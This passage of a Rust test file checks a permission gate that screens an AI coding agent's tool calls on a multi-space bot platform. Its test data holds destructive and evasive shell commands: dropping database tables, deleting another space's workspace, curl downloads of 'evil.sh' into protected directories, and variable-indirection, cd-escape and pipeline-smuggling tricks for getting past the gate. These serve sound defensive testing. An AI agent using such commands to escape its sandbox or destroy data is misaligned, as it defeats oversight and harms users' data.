        let _ = std::fs::remove_dir_all(&dir);
    }

    /// #HorsieDev/211, #HorsieDev/214: runs on every OS. The Windows test job (run 53015907327)
    /// showed these exact calls ALLOWED there before Windows had a path policy. Every OS must deny
    /// them through the real policy (see `windows_matrix` for every Windows spelling).
    #[tokio::test]
    async fn gate_denies_protected_calls_on_every_os() {
        let dir = make_temp_dir("ti-cc-gate-fail-closed");
        let store = SessionStore::open(&dir).expect("open store");
        let space_a = store.list_user_spaces().unwrap()[0].clone();
        let space_b = store.create_space("Space B").expect("create space b");
        let bot_a = store
            .ensure_space_bot(&space_a.id, ThinkingLevel::Off)
            .expect("ensure bot a");
        let bot_b = store
            .ensure_space_bot(&space_b.id, ThinkingLevel::Off)
            .expect("ensure bot b");
        let session = store
            .create_session_in_space(&space_a.id, Some("Dev".into()), "claude_code", "sonnet")
            .expect("create session");

        let ws_a = store.workspace_dir(&space_a.id);
        std::fs::create_dir_all(&ws_a).unwrap();
        let own_bin = bot_a.bot_dir.join("bin");
        let own_script = own_bin.join("ops").join("worker-logs.sh");
        let foreign_script = bot_b.bot_dir.join("bin").join("ops").join("worker-logs.sh");
        for script in [&own_script, &foreign_script] {
            std::fs::create_dir_all(script.parent().unwrap()).unwrap();
            std::fs::write(script, "#!/bin/sh\necho logs\n").unwrap();
        }
        let canonical_data = std::fs::canonicalize(&dir).unwrap();

        let gate = ClaudeCodePreToolUseGate::new(
            store.clone(),
            ApprovalBroker::new(),
            broadcast::channel(16).0,
            session.id.clone(),
            dir.join("gate-dir"),
        );
        let cfg = make_config(&session.id, &ws_a, PermissionMode::FullAuto, true);
        let run = |tool: &'static str, input: Value| {
            let gate = &gate;
            let cfg = &cfg;
            let ws = ws_a.clone();
            async move {
                let mut payload = json!({ "tool_name": tool, "tool_input": input });
                payload["cwd"] = json!(ws.to_string_lossy());
                gate.evaluate(&payload, cfg, CancellationToken::new()).await
            }
        };

        let bash_cmds = [
            format!("sqlite3 {} \"DROP TABLE spaces\"", dir.join("ti.db").display()),
            format!("BIN={}; echo hi > $BIN/evil.sh", own_bin.display()),
            format!("BIN={}; echo x > \"${{BIN%}}/evil.sh\"", own_bin.display()),
            format!("sed -i 's/a/b/' {}", own_script.display()),
            format!("cat {}/b\\in/ops/worker-logs.sh", bot_b.bot_dir.display()),
            format!(
                "cd {}; cd /nonexistent-s180; echo '{{}}' > settings.json",
                canonical_data.display()
            ),
        ];
        let mut calls: Vec<(&'static str, Value)> = bash_cmds
            .iter()
            .map(|cmd| ("Bash", json!({ "command": cmd })))
            .collect();
        calls.push((
            "Write",
            json!({ "file_path": dir.join("settings.json").to_string_lossy(), "content": "{}" }),
        ));
        calls.push(("Read", json!({ "file_path": foreign_script.to_string_lossy() })));

        for (tool, input) in calls {
            let res = run(tool, input.clone()).await;
            assert!(res.is_err(), "{tool} {input} MUST be denied on every OS");
        }

        // Everyday calls in the workspace are allowed on every OS; PowerShell is blocked on
        // Windows (the gate doesn't parse it).
        assert!(run("WebSearch", json!({ "query": "rust" })).await.is_ok());
        assert!(run("Bash", json!({ "command": "ls" })).await.is_ok());
        assert!(
            run("Read", json!({ "file_path": ws_a.join("README.md").to_string_lossy() }))
                .await
                .is_ok()
        );
        if cfg!(windows) {
            let res = run("PowerShell", json!({ "command": "Get-ChildItem" })).await;
            assert!(res.is_err_and(|r| r.contains("PowerShell")), "PowerShell must be blocked");
        }

        let _ = std::fs::remove_dir_all(&dir);
    }

    #[tokio::test]
    async fn regular_session_protects_ti_data_dir_and_allows_own_workspace_and_memory() {
        let dir = make_temp_dir("ti-cc-gate-regular");
        let store = SessionStore::open(&dir).expect("open store");
        let space_a = store.list_user_spaces().unwrap()[0].clone();
        let space_b = store.create_space("Space B").expect("create space b");
        let bot_a = store
            .ensure_space_bot(&space_a.id, ThinkingLevel::Off)
            .expect("ensure bot a");
        let session = store
            .create_session_in_space(&space_a.id, Some("Dev".into()), "claude_code", "sonnet")
            .expect("create session");

        let ws_a = store.workspace_dir(&space_a.id);
        let ws_b = store.workspace_dir(&space_b.id);
        let mem_a = store.space_memory_dir(&space_a.id);
        let mem_b = store.space_memory_dir(&space_b.id);
        std::fs::create_dir_all(&ws_a).unwrap();
        std::fs::create_dir_all(&ws_b).unwrap();
        std::fs::create_dir_all(&mem_a).unwrap();
        std::fs::create_dir_all(&mem_b).unwrap();

        let approval_broker = ApprovalBroker::new();
        let (events, mut rx) = broadcast::channel(64);
        let gate_dir = dir.join("gate-dir");
        let gate = Arc::new(ClaudeCodePreToolUseGate::new(
            store.clone(),
            approval_broker.clone(),
            events,
            session.id.clone(),
            gate_dir,
        ));

        let unattended_cfg = make_config(&session.id, &ws_a, PermissionMode::FullAuto, true);

        // Allowed: own workspace, own space memory, normal dev bash in own workspace
        assert!(
            gate.evaluate(
                &json!({
                    "tool_name": "Write",
                    "tool_input": { "file_path": ws_a.join("src/main.rs").to_string_lossy() },
                    "cwd": ws_a.to_string_lossy()
                }),
                &unattended_cfg,
                CancellationToken::new(),
            )
            .await
            .is_ok()
        );
        assert!(
            gate.evaluate(
                &json!({
                    "tool_name": "Write",
                    "tool_input": { "file_path": mem_a.join("notes.md").to_string_lossy() },
                    "cwd": ws_a.to_string_lossy()
                }),
                &unattended_cfg,
                CancellationToken::new(),
            )
            .await
            .is_ok()
        );
        assert!(
            gate.evaluate(
                &json!({
                    "tool_name": "Bash",
                    "tool_input": { "command": "cargo test --workspace && echo ok > notes.txt" },
                    "cwd": ws_a.to_string_lossy()
                }),
                &unattended_cfg,
                CancellationToken::new(),
            )
            .await
            .is_ok()
        );

        // Blocked in unattended mode: ti.db, settings.json, bots/, other space's workspace/memory
        for protected in [
            dir.join("ti.db"),
            dir.join("settings.json"),
            bot_a.bot_dir.join("agent.md"),
            ws_b.join("README.md"),
            mem_b.join("index.md"),
        ] {
            let res = gate
                .evaluate(
                    &json!({
                        "tool_name": "Write",
                        "tool_input": { "file_path": protected.to_string_lossy() },
                        "cwd": ws_a.to_string_lossy()
                    }),
                    &unattended_cfg,
                    CancellationToken::new(),
                )
                .await;
            assert!(
                res.is_err(),
                "unattended Write to {} must be blocked",
                protected.display()
            );
        }

        // Blocked via Bash in unattended mode
        for cmd in [
            format!("sqlite3 {} \"DROP TABLE spaces\"", dir.join("ti.db").display()),
            format!("echo '{{}}' > {}", dir.join("settings.json").display()),
            format!("rm -rf {}", ws_b.display()),
            "rm ../../settings.json".to_string(),
        ] {
            let res = gate
                .evaluate(
                    &json!({
                        "tool_name": "Bash",
                        "tool_input": { "command": cmd },
                        "cwd": ws_a.to_string_lossy()
                    }),
                    &unattended_cfg,
                    CancellationToken::new(),
                )
                .await;
            assert!(res.is_err(), "unattended Bash '{cmd}' must be blocked");
        }

        // Attended mode: prompts ApprovalBroker; Deny blocks, AllowOnce permits.
        let attended_cfg = make_config(&session.id, &ws_a, PermissionMode::FullAuto, false);
        let broker_for_deny = approval_broker.clone();
        let deny_task = tokio::spawn(async move {
            while let Ok(ev) = rx.recv().await {
                if let AgentEvent::ApprovalRequested { request } = ev {
                    let _ = broker_for_deny
                        .submit(&request.id, ApprovalDecision::Deny("No way".into()));
                    break;
                }
            }
        });
        let deny_res = gate
            .evaluate(
                &json!({
                    "tool_name": "Edit",
                    "tool_input": { "file_path": dir.join("settings.json").to_string_lossy() },
                    "cwd": ws_a.to_string_lossy()
                }),
                &attended_cfg,
                CancellationToken::new(),
            )
            .await;
        deny_task.await.unwrap();
        assert_eq!(deny_res.unwrap_err(), "No way");

        // Now subscribe fresh and approve.
        let mut rx2 = gate.events.subscribe();
        let broker_for_allow = approval_broker.clone();
        let allow_task = tokio::spawn(async move {
            while let Ok(ev) = rx2.recv().await {
                if let AgentEvent::ApprovalRequested { request } = ev {
                    let _ = broker_for_allow.submit(&request.id, ApprovalDecision::AllowOnce);
                    break;
                }
            }
        });
        let allow_res = gate
            .evaluate(
                &json!({
                    "tool_name": "Edit",
                    "tool_input": { "file_path": dir.join("settings.json").to_string_lossy() },
                    "cwd": ws_a.to_string_lossy()
                }),
                &attended_cfg,
                CancellationToken::new(),
            )
            .await;
        allow_task.await.unwrap();
        assert!(allow_res.is_ok(), "explicitly approved edit must succeed");

        let _ = std::fs::remove_dir_all(&dir);
    }

    #[tokio::test]
    async fn hook_script_end_to_end_allows_blocks_and_fails_closed() {
        let dir = make_temp_dir("ti-cc-gate-e2e");
        let store = SessionStore::open(&dir).expect("open store");
        let space = store.list_user_spaces().unwrap()[0].clone();
        let bot = store
            .ensure_space_bot(&space.id, ThinkingLevel::Off)
            .expect("ensure bot");
        let ws = store.workspace_dir(&space.id);
        let bot_mem = store.bot_memory_dir(&bot.id);
        std::fs::create_dir_all(&ws).unwrap();
        std::fs::create_dir_all(&bot_mem).unwrap();

        let extensions = ExtensionHost::new(ToolRegistry::new(), ProviderRegistry::new());
        let agent = Agent::new(extensions);
        let (events, _rx) = broadcast::channel(64);
        let cfg = make_config(&bot.session_id, &ws, PermissionMode::FullAuto, true);
        let gate_dir_path = ClaudeCodeGatePluginDir::allocate_path();
        let gate = Arc::new(ClaudeCodePreToolUseGate::new(
            store.clone(),
            agent.approval_broker.clone(),
            events.clone(),
            bot.session_id.clone(),
            gate_dir_path.clone(),
        ));
        let tool_ctx = ToolContext {
            session_id: bot.session_id.clone(),
            working_dir: ws.clone(),
            cancel: CancellationToken::new(),
            question_broker: QuestionBroker::new(),
            events,
            subagent_executor: None,
        };
        let policy = BridgePolicy::new(agent, cfg, Vec::new());
        let bridge = LocalMcpBridge::start_with_gate(Vec::new(), tool_ctx, Some(policy), Some(gate))
            .await
            .expect("start bridge");
        let plugin_dir = ClaudeCodeGatePluginDir::create_at(
            gate_dir_path,
            &bridge.gate_url(),
            bridge.gate_token(),
        )
        .expect("create gate plugin dir");
        let script = plugin_dir.script_path();

        // 1. Allowed write to bot_dir/memory/ -> exit 0
        let ok_payload = serde_json::to_vec(&json!({
            "tool_name": "Write",
            "tool_input": { "file_path": bot_mem.join("memo.md").to_string_lossy() },
            "cwd": ws.to_string_lossy()
        }))
        .unwrap();
        let (code, _stdout, stderr) = run_hook_script(&script, &ok_payload).await;
        assert_eq!(code, 0, "bot_dir/memory write must exit 0; stderr={stderr}");

        // 2. Blocked write to workspace -> exit 2 with reason on stderr
        let blocked_payload = serde_json::to_vec(&json!({
            "tool_name": "Write",
            "tool_input": { "file_path": ws.join("Cargo.toml").to_string_lossy() },
            "cwd": ws.to_string_lossy()
        }))
        .unwrap();
        let (code, _stdout, stderr) = run_hook_script(&script, &blocked_payload).await;
        assert_eq!(code, 2, "workspace write must exit 2");
        assert!(
            stderr.contains("read-only"),
            "expected read-only reason on stderr, got: {stderr}"
        );

        // 3. Malformed JSON -> fail-closed exit 2
        let (code, _stdout, stderr) = run_hook_script(&script, b"{not valid json").await;
        assert_eq!(code, 2, "malformed payload must fail-closed with exit 2");
        assert!(
            stderr.contains("Invalid PreToolUse"),
            "expected parse error reason on stderr, got: {stderr}"
        );

        // 4. Bridge shut down -> fail-closed exit 2
        bridge.shutdown().await;
        let (code, _stdout, stderr) = run_hook_script(&script, &ok_payload).await;
        assert_eq!(code, 2, "unavailable bridge must fail-closed with exit 2");
        assert!(
            stderr.contains("unavailable"),
            "expected unavailable reason on stderr, got: {stderr}"
        );

        drop(plugin_dir);
        let _ = std::fs::remove_dir_all(&dir);
    }

    #[tokio::test]
    async fn hook_script_hardening_noproxy_timeout_mode_and_exit_2_on_any_error() {
        let dir = make_temp_dir("ti-cc-gate-script-hardening");
        let gate_dir_path = dir.join("gate");
        let plugin_dir = ClaudeCodeGatePluginDir::create_at(
            gate_dir_path,
            "http://127.0.0.1:9/hook/pre-tool-use",
            "test-token",
        )
        .expect("create gate plugin dir");
        let script_path = plugin_dir.script_path();
        let content = std::fs::read_to_string(&script_path).expect("read script");

        assert!(
            content.contains("--noproxy '*'"),
            "hook script must bypass proxy for loopback requests"
        );
        assert!(
            content.contains("--max-time 585"),
            "hook script curl timeout must be strictly shorter than 600s hooks.json timeout"
        );

        #[cfg(unix)]
        {
            use std::os::unix::fs::PermissionsExt;
            let mode = std::fs::metadata(&script_path)
                .expect("stat script")
                .permissions()
                .mode()
                & 0o777;
            assert_eq!(mode, 0o700, "pre_tool_use.sh must be created with mode 0700");

            // The script runs the curl it was built with (#HorsieDev/214 F4), so each stub is
            // baked in with `build_hook_script(.., Some(stub))`. Only a clean `200` allows;
            // anything else (an error code, a malformed response, curl dying) exits 2, never 1.
            let stub_bin = dir.join("stub-bin");
            std::fs::create_dir_all(&stub_bin).unwrap();
            for (name, body, expected) in [
                ("allow", "printf 'ok\\n200'\nexit 0", 0),
                ("deny", "printf 'denied by gate\\n403'\nexit 0", 2),
                ("malformed", "printf 'garbage-without-a-status-line'\nexit 0", 2),
                ("killed", "kill -9 $$", 2),
                ("exit-1", "exit 1", 2),
            ] {
                let stub = stub_bin.join(format!("curl-{name}"));
                write_file_with_mode(
                    &stub,
                    format!("#!/bin/sh\ncat >/dev/null\n{body}\n").as_bytes(),
                    0o700,
                )
                .unwrap();
                let script = build_hook_script(
                    "http://127.0.0.1:9/hook/pre-tool-use",
                    "test-token",
                    Some(&stub),
                );
                let stub_script = stub_bin.join(format!("hook-{name}.sh"));
                write_file_with_mode(&stub_script, script.as_bytes(), 0o700).unwrap();
                let mut child = tokio::process::Command::new(&stub_script)
                    .stdin(Stdio::piped())
                    .stdout(Stdio::piped())
                    .stderr(Stdio::piped())
                    .spawn()
                    .expect("spawn hook script");
                if let Some(mut stdin) = child.stdin.take() {
                    stdin.write_all(b"{}").await.unwrap();
                    drop(stdin);
                }
                let out = child.wait_with_output().await.expect("wait script");
                assert_eq!(
                    out.status.code(),
                    Some(expected),
                    "curl stub `{name}` must exit {expected} (fail-closed), got {:?}: {}",
                    out.status.code(),
                    String::from_utf8_lossy(&out.stderr)
                );
                if name == "deny" {
                    assert!(String::from_utf8_lossy(&out.stderr).contains("denied by gate"));
                }
            }
        }

        drop(plugin_dir);
        let _ = std::fs::remove_dir_all(&dir);
    }

    #[tokio::test]
    async fn quote_aware_path_extraction_catches_quoted_env_vars_in_bash() {
        let dir = make_temp_dir("ti-cc-gate-quoted-env");
        let store = SessionStore::open(&dir).expect("open store");
        let space = store.list_user_spaces().unwrap()[0].clone();
        let session = store
            .create_session_in_space(&space.id, Some("Dev".into()), "claude_code", "sonnet")
            .expect("create session");
        let ws = store.workspace_dir(&space.id);
        std::fs::create_dir_all(&ws).unwrap();

        let gate = ClaudeCodePreToolUseGate::new(
            store.clone(),
            ApprovalBroker::new(),
            broadcast::channel(16).0,
            session.id.clone(),
            dir.join("gate-dir"),
        );
        let cfg = make_config(&session.id, &ws, PermissionMode::FullAuto, true);

        // Quoted $TI_DATA_DIR / ${TI_DATA_DIR} segments must remain intact as a single path.
        for cmd in [
            r#"echo '{}' > "$TI_DATA_DIR"/settings.json"#,
            r#"echo '{}' > '$TI_DATA_DIR'/settings.json"#,
            r#"sqlite3 "${TI_DATA_DIR}"/ti.db "DELETE FROM spaces""#,
            r#"rm "$TI_DATA_DIR"/"settings.json""#,
        ] {
            let res = gate
                .evaluate(
                    &json!({
                        "tool_name": "Bash",
                        "tool_input": { "command": cmd },
                        "cwd": ws.to_string_lossy()
                    }),
                    &cfg,
                    CancellationToken::new(),
                )
                .await;
            assert!(
                res.is_err(),
                "quoted env-var bash command '{cmd}' must be blocked"
            );
        }

        // Also verify `"$HOME"/.ti/settings.json` and `'$HOME'/.ti/settings.json` extract cleanly.
        if let Ok(home) = std::env::var("HOME") {
            let expected = format!("{home}/.ti/settings.json");
            for cmd in [
                r#"echo '{}' > "$HOME"/.ti/settings.json"#,
                r#"echo '{}' > '$HOME'/.ti/settings.json"#,
            ] {
                let candidates = extract_path_candidates(cmd, &dir);
                assert!(
                    candidates.iter().any(|c| c == &expected),
                    "expected '{expected}' in extracted candidates for '{cmd}', got {candidates:?}"
                );
            }
        }

        let _ = std::fs::remove_dir_all(&dir);
    }

    #[cfg(unix)] // Unix-only: builds Bash commands from native paths left unquoted, which Git Bash unescapes (`C:\x` -> `C:x`). Windows twins: claude_code_gate_windows_matrix.rs (#HorsieDev/214)
    #[tokio::test]
    async fn maintainer_gate_allows_readonly_pipelines_and_own_manifest_bin_and_blocks_escalation() {
        let dir = make_temp_dir("ti-cc-gate-ro-pipelines-bin");
        let store = SessionStore::open(&dir).expect("open store");
        let space_a = store.create_space("Alpha").expect("create space A");
        let space_b = store.create_space("Beta").expect("create space B");
        let bot_a = store
            .ensure_space_bot(&space_a.id, ThinkingLevel::Off)
            .expect("bot A");
        let bot_b = store
            .ensure_space_bot(&space_b.id, ThinkingLevel::Off)
            .expect("bot B");
        let ws_a = store.workspace_dir(&space_a.id);
        let ws_b = store.workspace_dir(&space_b.id);
        std::fs::create_dir_all(&ws_a).unwrap();
        std::fs::create_dir_all(&ws_b).unwrap();

        let bot_a_bin = bot_a.bot_dir.join("bin");
        let bot_b_bin = bot_b.bot_dir.join("bin");
        std::fs::create_dir_all(&bot_a_bin).unwrap();
        std::fs::create_dir_all(&bot_b_bin).unwrap();

        let ghs_a = bot_a_bin.join("ghs");
        let cycle_a = bot_a_bin.join("cycle-check.sh");
        let evil_a = bot_a_bin.join("evil.sh");
        let ghs_b = bot_b_bin.join("ghs");
        for p in [&ghs_a, &cycle_a, &evil_a, &ghs_b] {
            write_file_with_mode(p, b"#!/bin/sh\necho ok\n", 0o755).unwrap();
        }
        horsie_core::policy::write_bot_readonly_bin_manifest(
            &bot_a.bot_dir,
            &[
                horsie_core::policy::ReadonlyBinEntry::script("ghs"),
                horsie_core::policy::ReadonlyBinEntry::script("cycle-check.sh"),
            ],
        )
        .unwrap();

        let gate = ClaudeCodePreToolUseGate::new(
            store.clone(),
            ApprovalBroker::new(),
            broadcast::channel(16).0,
            bot_a.session_id.clone(),
            dir.join("gate-dir"),
        );
        let cfg = make_config(&bot_a.session_id, &ws_a, PermissionMode::FullAuto, true);

        // 1. Read-only pipelines & allowlisted own bin/ scripts are ALLOWED.
        for cmd in [
            "ls | wc -l".to_string(),
            "cat README.md | sort | uniq".to_string(),
            format!("git -C {} log --oneline | head -3", ws_a.display()),
            format!("{} pr list -R org/repo", ghs_a.display()),
            format!("{} | head -20", cycle_a.display()),
        ] {
            let res = gate
                .evaluate(
                    &json!({
                        "tool_name": "Bash",
                        "tool_input": { "command": cmd },
                        "cwd": ws_a.to_string_lossy()
                    }),
                    &cfg,
                    CancellationToken::new(),
                )
                .await;
            assert!(res.is_ok(), "expected allowed command '{cmd}', got {res:?}");
        }

        // 2. Cross-space pipelines, unsafe pipes, unlisted/other-bot bin/ scripts, and
        //    cross-space args to allowlisted bin/ scripts are BLOCKED.
        for cmd in [
            format!("cat {}/secret.txt | head -1", ws_b.display()),
            format!("cat ../{}/secret.txt | head -1", space_b.id),
            format!("ls | grep foo {}/secret.txt", ws_b.display()),
            "ls | tee /tmp/pwn".to_string(),
            "ls | sort -o /tmp/pwn".to_string(),
            format!("{} --help", evil_a.display()),
            format!("{} pr list", ghs_b.display()),
            format!("{} {}/secret.txt", ghs_a.display(), ws_b.display()),
            format!("{} $SECRET", ghs_a.display()),
        ] {
            let res = gate
                .evaluate(
                    &json!({
                        "tool_name": "Bash",
                        "tool_input": { "command": cmd },
                        "cwd": ws_a.to_string_lossy()
                    }),
                    &cfg,
                    CancellationToken::new(),
                )
                .await;
            assert!(res.is_err(), "expected blocked command '{cmd}'");
        }

        // 3. Maintainer CANNOT write/edit inside its own bin/ or readonly-bin.json manifest.
        for tool in ["Write", "Edit"] {
            for target in [
                ghs_a.clone(),
                bot_a_bin.join("new.sh"),
                horsie_core::policy::bot_readonly_bin_manifest_path(&bot_a.bot_dir),
            ] {
                let res = gate
                    .evaluate(
                        &json!({
                            "tool_name": tool,
                            "tool_input": { "file_path": target.to_string_lossy() },
                            "cwd": ws_a.to_string_lossy()
                        }),
                        &cfg,
                        CancellationToken::new(),
                    )
                    .await;
                assert!(
                    res.is_err(),
                    "expected {tool} on '{}' to be blocked for maintainer",
                    target.display()
                );
            }
        }

        let _ = std::fs::remove_dir_all(&dir);
    }

    #[cfg(unix)] // Unix-only: builds Bash commands from native paths left unquoted, which Git Bash unescapes (`C:\x` -> `C:x`). Windows twins: claude_code_gate_windows_matrix.rs (#HorsieDev/214)
    #[tokio::test]
    async fn regular_session_allows_readonly_protected_refs_dev_null_sinks_and_cd_relative_workspace_paths()
    {
        let dir = make_temp_dir("ti-cc-gate-fp-allow");
        let store = SessionStore::open(&dir).expect("open store");
        let space = store.list_user_spaces().unwrap()[0].clone();
        let bot = store
            .ensure_space_bot(&space.id, ThinkingLevel::Off)
            .expect("ensure bot");
        let session = store
            .create_session_in_space(&space.id, Some("Dev".into()), "claude_code", "sonnet")
            .expect("create session");

        let ws = store.workspace_dir(&space.id);
        let ops_repo = ws.join("ops");
        let quoted_repo = ws.join("my repo");
        std::fs::create_dir_all(&ops_repo).unwrap();
        std::fs::create_dir_all(&quoted_repo).unwrap();
        let bot_bin = bot.bot_dir.join("bin");
        std::fs::create_dir_all(&bot_bin).unwrap();

        let gate = ClaudeCodePreToolUseGate::new(
            store.clone(),
            ApprovalBroker::new(),
            broadcast::channel(16).0,
            session.id.clone(),
            dir.join("gate-dir"),
        );
        let cfg = make_config(&session.id, &ws, PermissionMode::FullAuto, true);

        // 1. Multi-line read-only script referencing a protected bot bin/ via $BIN +
        //    curl with -o /dev/null in a for-loop -> ALLOWED.
        let legacy_bin = dir.join("legacy-bots/space-bot-abc/bin");
        let readonly_probe_cmd = format!(
            "BIN={}; [ -d $BIN ] || BIN={}; echo $BIN; ls $BIN $BIN/ops\n\
             curl -s -w ' %{{http_code}} %{{time_total}}\\n' https://api.example.com/api/health\n\
             for u in a b; do curl -s -o /dev/null https://api.example.com/$u; done",
            bot_bin.display(),
            legacy_bin.display(),
        );
        let res = gate
            .evaluate(
                &json!({
                    "tool_name": "Bash",
                    "tool_input": { "command": readonly_probe_cmd },
                    "cwd": ws.to_string_lossy()
                }),
                &cfg,
                CancellationToken::new(),
            )
            .await;
        assert!(
            res.is_ok(),
            "read-only BIN ref + curl -o /dev/null must be allowed, got: {res:?}"
        );

        // 2. Other read-only inspections and /dev/null sinks targeting protected paths -> ALLOWED.
        for cmd in [
            format!("BIN={}; test -d \"$BIN\" && ls \"$BIN\" 2>/dev/null", bot_bin.display()),
            format!("BIN=\"{}\"; ls \"$BIN\"", bot_bin.display()),
            format!("cat {}/agent.md >/dev/null 2>&1", bot.bot_dir.display()),
            format!("stat {} && file {} && head -n 5 {}/agent.md", bot_bin.display(), bot_bin.display(), bot.bot_dir.display()),
            format!("find {} -maxdepth 2 -type f", bot.bot_dir.display()),
            format!(
                "curl -s --output /dev/null https://api.example.com/health && ls {}",
                bot_bin.display()
            ),
            // Executing a script under `<data_dir>/bots/*/bin/...` with leading env vars
            // and `2>&1 | tail -200 | cut -c1-300` does NOT modify the script -> ALLOWED.
            format!(
                "LIMIT=200 {}/ops/worker-logs.sh main uptime 130 2>&1 | tail -200 | cut -c1-300",
                bot_bin.display()
            ),
            format!(
                "BIN={}; $BIN/ops/worker-logs.sh main uptime 130 2>&1 | tail -200",
                bot_bin.display()
            ),
        ] {
            let res = gate
                .evaluate(
                    &json!({
                        "tool_name": "Bash",
                        "tool_input": { "command": cmd },
                        "cwd": ws.to_string_lossy()
                    }),
                    &cfg,
                    CancellationToken::new(),
                )
                .await;
            assert!(res.is_ok(), "read-only command '{cmd}' must be allowed: {res:?}");
        }

        // 3. `cd` into a workspace subdirectory + relative sibling path (`../ops-force`)
        //    resolves inside the space's own workspace -> ALLOWED.
        for cmd in [
            format!("cd {} && git worktree add ../ops-force -b fix-1", ops_repo.display()),
            "cd ops && git worktree add ../ops-force -b fix-1".to_string(),
            "cd \"my repo\" && git worktree add ../ops-force -b fix-1".to_string(),
            "cd ops/sub && cd .. && git worktree add ../ops-force -b fix-1".to_string(),
            "pushd ops && git worktree add ../ops-force -b fix-1 && popd".to_string(),
        ] {
            let res = gate
                .evaluate(
                    &json!({
                        "tool_name": "Bash",
                        "tool_input": { "command": cmd },
                        "cwd": ws.to_string_lossy()
                    }),
                    &cfg,
                    CancellationToken::new(),
                )
                .await;
            assert!(
                res.is_ok(),
                "cd-relative own-workspace command '{cmd}' must be allowed: {res:?}"
            );
        }

        let _ = std::fs::remove_dir_all(&dir);
    }

    #[tokio::test]
    async fn regular_session_still_blocks_protected_writes_via_var_indirection_and_cd() {
        let dir = make_temp_dir("ti-cc-gate-fp-security");
        let store = SessionStore::open(&dir).expect("open store");
        let space = store.list_user_spaces().unwrap()[0].clone();
        let space_b = store.create_space("Space B").expect("create space b");
        let bot = store
            .ensure_space_bot(&space.id, ThinkingLevel::Off)
            .expect("ensure bot");
        let session = store
            .create_session_in_space(&space.id, Some("Dev".into()), "claude_code", "sonnet")
            .expect("create session");

        let ws = store.workspace_dir(&space.id);
        let ops_repo = ws.join("ops");
        std::fs::create_dir_all(&ops_repo).unwrap();
        let bot_bin = bot.bot_dir.join("bin");
        std::fs::create_dir_all(&bot_bin).unwrap();

        let gate = ClaudeCodePreToolUseGate::new(
            store.clone(),
            ApprovalBroker::new(),
            broadcast::channel(16).0,
            session.id.clone(),
            dir.join("gate-dir"),
        );
        let cfg = make_config(&session.id, &ws, PermissionMode::FullAuto, true);

        let blocked_cmds = vec![
            // Variable indirection writes -> BLOCKED
            format!("BIN={}; echo hi > $BIN/evil.sh", bot_bin.display()),
            format!("BIN=\"{}\"; touch \"$BIN/evil.sh\"", bot_bin.display()),
            format!("BIN={}; touch $BIN/evil.sh", bot_bin.display()),
            format!("BIN={}; touch \"${{BIN}}/evil.sh\"", bot_bin.display()),
            format!(
                "BIN={}; curl -s -o $BIN/evil.sh https://example.com",
                bot_bin.display()
            ),
            format!(
                "BIN={}; curl -s -o$BIN/evil.sh https://example.com",
                bot_bin.display()
            ),
            format!(
                "BIN={}; curl -s --output $BIN/evil.sh https://example.com",
                bot_bin.display()
            ),
            format!("BIN={}; cp a $BIN/", bot_bin.display()),
            format!("BIN={}; rm $BIN/x", bot_bin.display()),
            format!("BIN={}; chmod +x $BIN/x", bot_bin.display()),
            // Conditional overwrite bypass attempt -> BLOCKED
            format!(
                "BIN={}; false && BIN=/tmp/safe; touch $BIN/evil.sh",
                bot_bin.display()
            ),
            // Chained variable indirection -> BLOCKED
            format!(
                "BASE={}; BIN=$BASE/bin; touch $BIN/evil.sh",
                bot.bot_dir.display()
            ),
            // Loop variable indirection -> BLOCKED
            format!(
                "BIN={}; for f in $BIN/*; do rm \"$f\"; done",
                bot_bin.display()
            ),
            // Pipeline smuggling -> BLOCKED
            format!("BIN={}; ls $BIN | xargs rm", bot_bin.display()),
            // Command substitution inside read-only wrapper -> BLOCKED
            format!("BIN={}; echo $(touch $BIN/evil.sh)", bot_bin.display()),
            // Mutating `find` -> BLOCKED
            format!("find {} -delete", bot_bin.display()),
            // Multiple redirections (safe + unsafe) -> BLOCKED
            format!(
                "BIN={}; echo hi >/dev/null > $BIN/evil.sh",
                bot_bin.display()
            ),
            // `cd` into protected bot dir + write -> BLOCKED
            format!("cd {} && touch bin/evil.sh", bot.bot_dir.display()),
            format!(
                "cd {} && echo '[]' > readonly-bin.json",
                bot.bot_dir.display()
            ),
            // Chained relative `cd` escaping workspace into bots/ -> BLOCKED
            format!(
                "cd {} && cd ../../bots/{} && rm -rf bin",
                ws.display(),
                bot.id
            ),
            // `cd` into workspace subdir then escaping to another space's workspace -> BLOCKED
            format!(
                "cd {} && git worktree add ../../{}/pwn -b evil",
                ops_repo.display(),
                space_b.id
            ),
            // `cd` via variable into protected dir + write -> BLOCKED
            format!("BIN={}; cd \"$BIN\" && touch evil.sh", bot_bin.display()),
            // Mutating/redirecting to a bot bin/ops script (even while invoking it) -> BLOCKED
            format!(
                "{}/ops/worker-logs.sh > {}/ops/worker-logs.sh",
                bot_bin.display(),
                bot_bin.display()
            ),
            format!("rm {}/ops/worker-logs.sh", bot_bin.display()),
            format!("chmod +x {}/ops/worker-logs.sh", bot_bin.display()),
            format!(
                "{}/ops/worker-logs.sh {}/readonly-bin.json",
                bot_bin.display(),
                bot.bot_dir.display()
            ),
        ];

        for cmd in blocked_cmds {
            let res = gate
                .evaluate(
                    &json!({
                        "tool_name": "Bash",
                        "tool_input": { "command": cmd },
                        "cwd": ws.to_string_lossy()
                    }),
                    &cfg,
                    CancellationToken::new(),
                )
                .await;
            assert!(
                res.is_err(),
                "security regression: mutating protected-path command '{cmd}' MUST be blocked"
            );
        }

        let _ = std::fs::remove_dir_all(&dir);
    }

    #[cfg(unix)] // Unix-only: builds Bash commands from native paths left unquoted, which Git Bash unescapes (`C:\x` -> `C:x`). Windows twins: claude_code_gate_windows_matrix.rs (#HorsieDev/214)
    #[tokio::test]
    async fn regular_session_restricts_bot_bin_exec_and_reads_strictly_to_own_space_bot() {
        let dir = make_temp_dir("ti-cc-gate-cross-space-bin");
        let store = SessionStore::open(&dir).expect("open store");
        let space_a = store.list_user_spaces().unwrap()[0].clone();
        let space_b = store.create_space("Space B").expect("create space b");
        let bot_a = store
            .ensure_space_bot(&space_a.id, ThinkingLevel::Off)
            .expect("ensure bot a");
        let bot_b = store
            .ensure_space_bot(&space_b.id, ThinkingLevel::Off)
            .expect("ensure bot b");
        let root_bot = store
            .ensure_space_bot(ROOT_SPACE_ID, ThinkingLevel::Off)
            .expect("ensure root bot");
        let session_a = store
            .create_session_in_space(&space_a.id, Some("Dev A".into()), "claude_code", "sonnet")
            .expect("create session a");

        let ws_a = store.workspace_dir(&space_a.id);
        std::fs::create_dir_all(&ws_a).unwrap();
        let bot_a_ops = bot_a.bot_dir.join("bin").join("ops");
